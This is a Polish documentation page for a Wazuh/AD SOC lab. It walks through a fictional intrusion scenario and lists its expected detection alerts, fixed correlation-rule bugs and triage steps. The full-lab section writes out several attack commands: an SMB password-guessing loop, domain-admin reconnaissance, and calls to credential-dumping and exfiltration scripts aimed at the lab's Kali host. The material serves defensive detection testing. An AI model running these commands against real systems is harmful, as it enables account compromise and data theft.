# 05 — Scenariusz incydentu INC-LAB-001: od uruchomienia labu do analizy

Ten dokument prowadzi przez jeden odtwarzalny incydent: od startu środowiska,
przez fikcyjne zdarzenia i alerty, po triage i raport. Wszystko, co jest tu
opisane jako „oczekiwany wynik", jest sprawdzane automatycznie na prawdziwym
managerze Wazuh 4.7.5 (job CI „Scenariusz incydentu").

> **Granice.** Zdarzenia są **fikcyjne**: hosty `wazuh-srv`, `ws01`, `dc01`,
> `ws02`, domena `soclab.local`, konta `akowalska`, `jnowak`, `vagrant` i adresy
> z `192.168.0.0/16` należą wyłącznie do tego labu. Ścieżka A nie uruchamia
> żadnego ataku ani połączenia sieciowego: runner wkłada zdarzenia do kolejki
> analysisd w lokalnym kontenerze przez `docker exec`. Ścieżka B (pełny lab)
> wolno uruchamiać tylko na VM-ach, które sam postawiłeś, albo w sieci, na którą
> masz pisemną zgodę. Skrypty w `attacks/` odrzucają cele spoza adresacji labu.

## Fabuła (fikcyjna)

20 listopada 2026 r. host Kali (`192.168.30.30`) w labie:

1. zgaduje hasła SSH do `wazuh-srv`, a potem loguje się jako `vagrant`;
2. zgaduje hasło konta `akowalska` przez SMB na `ws01`;
3. na `ws01` uruchamia `whoami /groups` i `net group "Domain Admins" /domain`;
4. uruchamia stager PowerShell (`-EncodedCommand`, `IEX` + `DownloadString`,
   połączenie do Kali na port 8080);
5. otwiera pamięć `lsass.exe` z maską `0x1410`;
6. dodaje wartość `Updater` w kluczu `Run`;
7. pakuje dane do `C:\Windows\Temp\loot.zip` (7-Zip) i wysyła je 20
   połączeniami do Kali.

Między krokami są **kroki kontrolne** (K1–K8): zdarzenia poniżej progu, spoza
zakresu Kali albo z innego hosta. Mają pokazać, że reguły korelacyjne nie
strzelają tam, gdzie nie powinny.

Pełna definicja: [`infrastructure/docker/scenarios/inc-lab-001.json`](../infrastructure/docker/scenarios/inc-lab-001.json).

## Ścieżka A — odtworzenie od czystego checkoutu (Docker, bez VM)

Wymagania: Linux lub macOS z Dockerem, Python 3.11+, ok. 2 GiB RAM, dostęp do
Docker Hub (`wazuh/wazuh-manager:4.7.5`). Nie trzeba instalować żadnych
pakietów Pythona dla samego scenariusza.

```bash
git clone https://github.com/Pawel123j/SOC-Home-Lab-Wazuh-AD-.git
cd SOC-Home-Lab-Wazuh-AD-

# 1. Izolowany manager Wazuh 4.7.5 z regułami repozytorium
#    (bez opublikowanych portów, bez agentów, z archives.json)
scripts/start_wazuh_test_manager.sh wazuh-scenario

# 2. Fikcyjny incydent w kolejności scenariusza
python3 scripts/run_incident_scenario.py --container wazuh-scenario --output /tmp/inc-lab-001.json

# 3. Sprzątanie
docker rm -f wazuh-scenario
```

Uruchamiaj na **świeżo postawionym** managerze: stan korelacji trzyma się
w pamięci analysisd do 30 minut, więc drugi przebieg na tym samym kontenerze
może dać dodatkowe alerty. Skrypt startowy zawsze tworzy kontener od nowa.

### Oczekiwany wynik

Komenda kończy się kodem `0` i wypisuje 17 linii `OK` oraz podsumowanie:

```text
OK   K1  wazuh-srv expected={} got={}
OK   K2  wazuh-srv expected={} got={}
OK   K3  wazuh-srv expected={} got={}
OK   K4  ws02      expected={} got={}
OK   K5  ws02      expected={'100212': 1, '100214': 1} got={'100212': 1, '100214': 1}
OK   K6  ws02      expected={'100233': 19} got={'100233': 19}
OK   A1  wazuh-srv expected={'100110': 1} got={'100110': 1}
OK   A2  wazuh-srv expected={'100111': 1} got={'100111': 1}
OK   A3  ws01      expected={'100120': 1} got={'100120': 1}
OK   K7  dc01      expected={'100250': 2} got={'100250': 2}
OK   A4  ws01      expected={'100297': 2} got={'100297': 2}
OK   K8  dc01      expected={'100230': 1, '100233': 19} got={'100230': 1, '100233': 19}
OK   A5  ws01      expected={'100212': 1, '100214': 1, '100299': 1} got={'100212': 1, '100214': 1, '100299': 1}
OK   A6  ws01      expected={'100210': 1} got={'100210': 1}
OK   A7  ws01      expected={'100240': 1} got={'100240': 1}
OK   A8  ws01      expected={'100232': 1} got={'100232': 1}
OK   A9  ws01      expected={'100231': 1, '100233': 19} got={'100231': 1, '100233': 19}
17/17 steps; 74 custom alerts in timeline
```

Krok przechodzi tylko wtedy, gdy alerty własne (reguły `100xxx` z repozytorium) wywołane
przez **jego** zdarzenia są dokładnie równe oczekiwanym. Alerty wbudowane
(np. `5710`, `60122`, `5712`, `40112`) są zapisane w pliku dowodowym, ale nie
są oceniane. Brak przetworzenia zdarzenia (brak wpisu w `archives.json`) jest
błędem, nie wynikiem.

Ostatni przebieg z 15 grudnia 2026 r. jest w
[`docs/evidence/inc-lab-001-2026-12-15.json`](evidence/inc-lab-001-2026-12-15.json).

### Oś czasu alertów dla analityka

Bez 57 alertów pomocniczych `100233` (level 3, pojedyncze połączenie):

| Krok | Czas scenariusza (UTC) | Host (`agent.name`) | Reguła | Level | MITRE | Co widać |
|---|---|---|---|---|---|---|
| A1 | 20:01 | wazuh-srv | `100110` | 12 | T1110.001 | 8 nieudanych logowań SSH z 192.168.30.30 w 120 s |
| A2 | 20:02 | wazuh-srv | `100111` | 14 | T1110.001, T1078 | udane logowanie `vagrant` z tego samego adresu |
| A3 | 20:05 | ws01 | `100120` | 11 | T1110.001, T1021.001 | 10 × 4625 (LogonType 3) z 192.168.30.30 na `akowalska` |
| A4 | 20:08 | ws01 | `100297` × 2 | 13 | T1110.001, T1087.002 | `whoami /groups`, `net group "Domain Admins"` po brute force |
| A5 | 20:12 | ws01 | `100212`, `100214`, `100299` | 11, 12, 14 | T1059.001, T1027, T1105, T1071.001 | stager PowerShell; 3. wskaźnik daje meta-alert |
| A6 | 20:15 | ws01 | `100210` | 14 | T1003.001 | `C:\Tools\dumper.exe` otwiera `lsass.exe` z `0x1410` |
| A7 | 20:17 | ws01 | `100240` | 9 | T1547.001 | `Run\Updater` = `AppData\Roaming\update.exe` |
| A8 | 20:20 | ws01 | `100232` | 6 | T1560.001 | `C:\Windows\Temp\loot.zip` z `7z.exe` |
| A9 | 20:21 | ws01 | `100231` | 12 | T1041, T1560.001 | 20. połączenie `7z.exe` do 192.168.30.30 po archiwum |

Na SSH `agent.name` to nazwa hosta managera (zdarzenia z jego własnego
`/var/log/auth.log`); w kontenerze CI jest to nazwa kontenera.

### Kroki kontrolne

| Krok | Co sprawdza | Oczekiwany wynik |
|---|---|---|
| K1 | 7 prób SSH z zakresu Kali (próg 8) | brak `100110` |
| K2, K3 | 10 prób SSH i sukces z `192.168.20.55` (spoza zakresu Kali) | brak `100110`/`100111`; wbudowane `5712`, `40112` |
| K4 | 9 × 4625 na `ws02` (próg 10) | brak `100120` |
| K5 | 2 wskaźniki PowerShell na `ws02` (próg 3) | `100212`, `100214`, brak `100299` |
| K6 | 19 połączeń `7z.exe` (próg 20) | 19 × `100233`, brak `100230` |
| K7 | rozpoznanie na `dc01` po brute force na `ws01` | 2 × `100250`, brak `100297` |
| K8 | 20 połączeń z `dc01` bez archiwum na tym hoście | `100230`, brak `100231` |

## Błędy, które ten scenariusz wykrył i które poprawiono

Do 15 grudnia 2026 r. cztery reguły korelacyjne **nigdy nie strzelały** na
managerze 4.7.5, choć przechodziły walidację statyczną:

| Reguła | Przyczyna | Poprawka |
|---|---|---|
| `100297`, `100299`, `100231` | `same_field agent.name`: `agent.name` nie jest polem dekodera, więc porównanie nigdy nie wychodziło | `<same_location />` (agent + kanał EventChannel) |
| `100230` | liczyła trafienia wbudowanej `61605` (level 0); analysisd nie zapamiętuje zdarzeń zakończonych regułą o poziomie 0 | nowa cegiełka `100233` (level 3), `100230` liczy jej trafienia |
| `100297`, `100299`, `100231` | opis z `$(agent.name)` dawał pusty tekst „on :" | opis bez tej zmiennej; host jest w `agent.name` |

Przy okazji zmierzono, że `frequency="2"` w `100297` oznacza jedno wcześniejsze
`100120`: **każde** polecenie rozpoznania po brute force daje alert (opis
reguły i dokumentacja mówiły wcześniej o dwóch poleceniach).

Runner fikstur (`run_wazuh_fixtures.py`) wysyła teraz każdą fiksturę jako osobny
agent: po naprawie `100299` trzy niezależne fikstury PowerShell składały się
w meta-alert i fikstura `100213` dostawała `100299`.

## Ścieżka B — ten sam scenariusz w pełnym labie (VM)

**Nie zwalidowano w tym repozytorium** (brak hosta z ~32 GiB RAM w CI).
Kolejność i oczekiwane reguły są te same co w ścieżce A.

1. Postaw lab: [02-installation.md](02-installation.md) (`vagrant up`,
   `ansible-playbook -i inventory.yml site.yml`).
2. Sprawdź telemetrię: na `ws01` uruchom jako administrator
   `scripts\windows\Invoke-DetectionFlowControl.ps1` i potwierdź alert `100212`
   w Dashboardzie (procedura w [HUMAN_ACTION_REQUIRED.md](../HUMAN_ACTION_REQUIRED.md)).
3. Wykonaj kroki w kolejności fabuły, wyłącznie z VM `kali` na VM-y labu:

   | Krok | Jak wywołać w labie |
   |---|---|
   | A1–A2 | `bash /root/attacks/01-brute-force-ssh.sh` (cel tylko `192.168.10.0/24` lub `192.168.20.0/24`) |
   | A3 | brak skryptu w `attacks/`; z Kali 10 prób złym hasłem: `for i in $(seq 10); do smbclient -L //192.168.20.20 -U 'SOCLAB\akowalska%zle-haslo'; done` (reguła: [brute-force-windows-rdp-smb.md](detections/brute-force-windows-rdp-smb.md)) |
   | A4 | na `ws01`: `whoami /groups`, `net group "Domain Admins" /domain` |
   | A5 | [attacks/03-powershell-empire.md](../attacks/03-powershell-empire.md) |
   | A6 | `attacks/02-mimikatz-simulation.ps1` na `ws01` |
   | A7 | wartość testowa w `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` (usuń po teście) |
   | A8–A9 | archiwum 7-Zip w `C:\Windows\Temp`, potem `attacks/05-data-exfiltration.py --target http://192.168.30.30:8000/upload` |

4. Zbierz alerty: `sudo jq -c 'select(.rule.id|test("^100"))' /var/ossec/logs/alerts/alerts.json`
   i porównaj z osią czasu powyżej. Brak alertu to wynik do diagnozy, a nie
   powód, żeby wpisać oczekiwane ID.
5. Po teście usuń wartość z klucza `Run`, archiwum i pliki odbiornika na Kali;
   najprościej `vagrant destroy`.

## Analiza incydentu (triage)

Przykład pracy analityka na alertach z osi czasu — pełny raport:
[`reports/INC-LAB-001-example.md`](../reports/INC-LAB-001-example.md).

1. **Pierwszy alert do eskalacji:** `100111` (level 14) — udane logowanie po
   brute force. Analityk sprawdza `data.srcip` (192.168.30.30), konto
   (`vagrant`) i od razu szuka tego adresu w pozostałych alertach.
2. **Pivot po adresie:** `data.win.eventdata.ipAddress: 192.168.30.30` daje
   `100120` na `ws01` — ten sam źródłowy host atakuje też Windows.
3. **Pivot po hoście:** `agent.name: ws01` w oknie od 20:05 pokazuje cały
   łańcuch: `100297` → `100299` → `100210` → `100240` → `100232` → `100231`.
4. **Ocena:** kompromitacja konta `akowalska` na `ws01`, wykonanie kodu przez
   PowerShell, próba zrzutu poświadczeń, trwałość i eksfiltracja do Kali.
   Konto `vagrant` na `wazuh-srv` również należy uznać za przejęte.
5. **Containment w labie:** odłączenie `ws01` od sieci host-only, reset haseł
   `akowalska` i `vagrant`, usunięcie `Run\Updater`, blokada 192.168.30.30.

## Ograniczenia

- Zdarzenia są syntetyczne i wstrzykiwane do kolejki managera. Scenariusz nie
  sprawdza zbierania przez agenta Windows, Sysmona ani prawdziwego AD.
- Agent `wazuh-srv` dla SSH to sam manager; w pełnym labie tak samo, bo atak
  SSH idzie na serwer Wazuha.
- Indexer i Dashboard nie są częścią tego joba; ten etap sprawdza osobno job
  „Przebieg manager → Indexer → Dashboard" na pojedynczym zdarzeniu.
- Czasy w tabelach to czasy fabuły. Okna korelacji (60–1800 s) liczą się od
  czasu przyjęcia zdarzenia przez manager, a runner wysyła zdarzenia jedno po
  drugim w ciągu ok. 1,5 minuty.
- Brak TP/FP: scenariusz pokazuje, że reguły działają na opisanych zdarzeniach,
  a nie jak często mylą się na normalnym ruchu.
